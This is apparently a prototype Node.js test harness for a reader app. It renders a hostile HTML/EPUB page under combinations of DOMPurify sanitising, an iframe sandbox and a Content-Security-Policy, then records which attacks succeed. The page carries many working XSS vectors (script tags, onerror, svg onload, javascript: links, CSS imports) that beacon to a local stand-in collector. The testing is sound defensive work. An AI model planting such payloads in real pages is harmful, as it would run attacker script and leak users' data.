// PROTOTYPE. A hostile EPUB or web page shown in the reader, with each protection alone, none and all.
import http from 'node:http'; import fs from 'node:fs'; import {createRequire} from 'node:module'
const puppeteer=createRequire(process.argv[2]+'/')('puppeteer-core').default??createRequire(process.argv[2]+'/')('puppeteer-core')
const E='http://127.0.0.1:8902', hits={}
http.createServer((q,r)=>{ const [,k,w]=q.url.split('/'); (hits[k]??=new Set()).add(w); r.writeHead(200,{'Access-Control-Allow-Origin':'*'}).end('x') }).listen(8902)
const evil=k=>{ const u=w=>`${E}/${k}/${w}`, js=w=>`parent.document.title='PWNED';new Image().src='${u(w)}'`
return `<h1>Kernels</h1><p id=quote>The kernel of a homomorphism is a normal subgroup.</p><math><mi>x</mi><mo>=</mo><mn>2</mn></math>
<script>${js('script')}</script><img src="${u('img')}"><img src=x onerror="${js('onerror')}"><svg onload="${js('svg-onload')}"><image href="${u('svg-image')}"/></svg>
<style>@import url(${u('css-import')});body{background:url(${u('css-bg')})}</style><link rel=stylesheet href="${u('link-css')}"><link rel=prefetch href="${u('prefetch')}">
<iframe src="${u('iframe')}"></iframe><video poster="${u('poster')}" src="${u('video')}"></video><object data="${u('object')}"></object><embed src="${u('embed')}">
<details open ontoggle="${js('ontoggle')}">d</details><input autofocus onfocus="${js('onfocus')}"><p style="background:url(${u('inline-style')})">s</p>
<form action="${u('form')}" id=f><button id=b>go</button></form><a id=j href="javascript:${js('js-link')}">j</a><a id=l href="${u('link-click')}">l</a>
<meta http-equiv=refresh content="1;url=${u('refresh')}">` }
const CSP="default-src 'none'; script-src 'self' 'nonce-abc'; style-src 'self' 'unsafe-inline'; img-src 'self' blob: data:; font-src 'self' data:; connect-src 'self'; frame-src 'self'; form-action 'self'; base-uri 'none'; frame-ancestors 'none'"
const cases={none:{},clean:{clean:1},sandbox:{sandbox:1},csp:{csp:1},'sandbox+csp':{sandbox:1,csp:1},'clean+sandbox':{clean:1,sandbox:1},all:{clean:1,sandbox:1,csp:1}}
http.createServer((q,r)=>{ if(q.url==='/purify.js') return r.writeHead(200,{'Content-Type':'text/javascript'}).end(fs.readFileSync('node_modules/dompurify/dist/purify.min.js'))
  const k=q.url.slice(1), c=cases[k]; if(!c) return r.writeHead(404).end()
  r.writeHead(200,{'Content-Type':'text/html',...(c.csp?{'Content-Security-Policy':CSP}:{})}).end(`<!doctype html><title>app</title><script nonce=abc src=/purify.js></script><img src="${E}/${k}/reply-image?learner-secret"><div id=h></div><script nonce=abc>
let html=${JSON.stringify(evil(k)).replace(/</g,'\\u003c')}; const c=${JSON.stringify(c)}
if(c.clean){ DOMPurify.addHook('uponSanitizeAttribute',(n,d)=>{ if(['src','href','xlink:href','poster','srcset','background'].includes(d.attrName)&&!/^(#|data:image\\/|blob:)/.test(d.attrValue)&&n.nodeName!=='A') d.keepAttr=false; if(d.attrName==='style') d.keepAttr=false }); html=DOMPurify.sanitize(html,{FORBID_TAGS:['style','form','input','button','video','audio','iframe'],ADD_TAGS:['semantics','annotation']}) }
const f=document.createElement('iframe'); if(c.sandbox) f.setAttribute('sandbox','allow-same-origin'); f.id='r'; f.srcdoc=html; document.getElementById('h').append(f)
f.onload=()=>{ try{ const p=f.contentDocument.getElementById('quote'); if(p){ p.innerHTML='<mark>'+p.textContent+'</mark>'; window.marked=true } window.maths=!!f.contentDocument.querySelector('math mi') }catch(e){ window.marked=window.marked||String(e) } }
</script>`) }).listen(8901)
const b=await puppeteer.launch({browser:'firefox',executablePath:'/usr/bin/firefox',headless:true})
await Promise.all(Object.keys(cases).map(async k=>{ const p=await b.newPage(); await p.goto('http://127.0.0.1:8901/'+k,{waitUntil:'load'}).catch(()=>{}); await new Promise(r=>setTimeout(r,700))
  for(const id of ['j','b','l']) await p.evaluate(id=>{ try{ document.getElementById('r').contentDocument.getElementById(id)?.click() }catch{} },id).catch(()=>{})
  await new Promise(r=>setTimeout(r,2500)); const s=await p.evaluate(()=>({title:document.title,marked:window.marked,maths:window.maths})).catch(e=>({title:'?'+e.message.slice(0,60)}))
  cases[k].out=`${k.padEnd(14)} script ran: ${s.title==='PWNED'?'YES':'no '}  highlight: ${s.marked}  maths kept: ${s.maths}  requests out (${hits[k]?.size??0}): ${[...(hits[k]??[])].join(' ')}` }))
console.log(Object.values(cases).map(c=>c.out).join('\n')); await b.close(); process.exit(0)
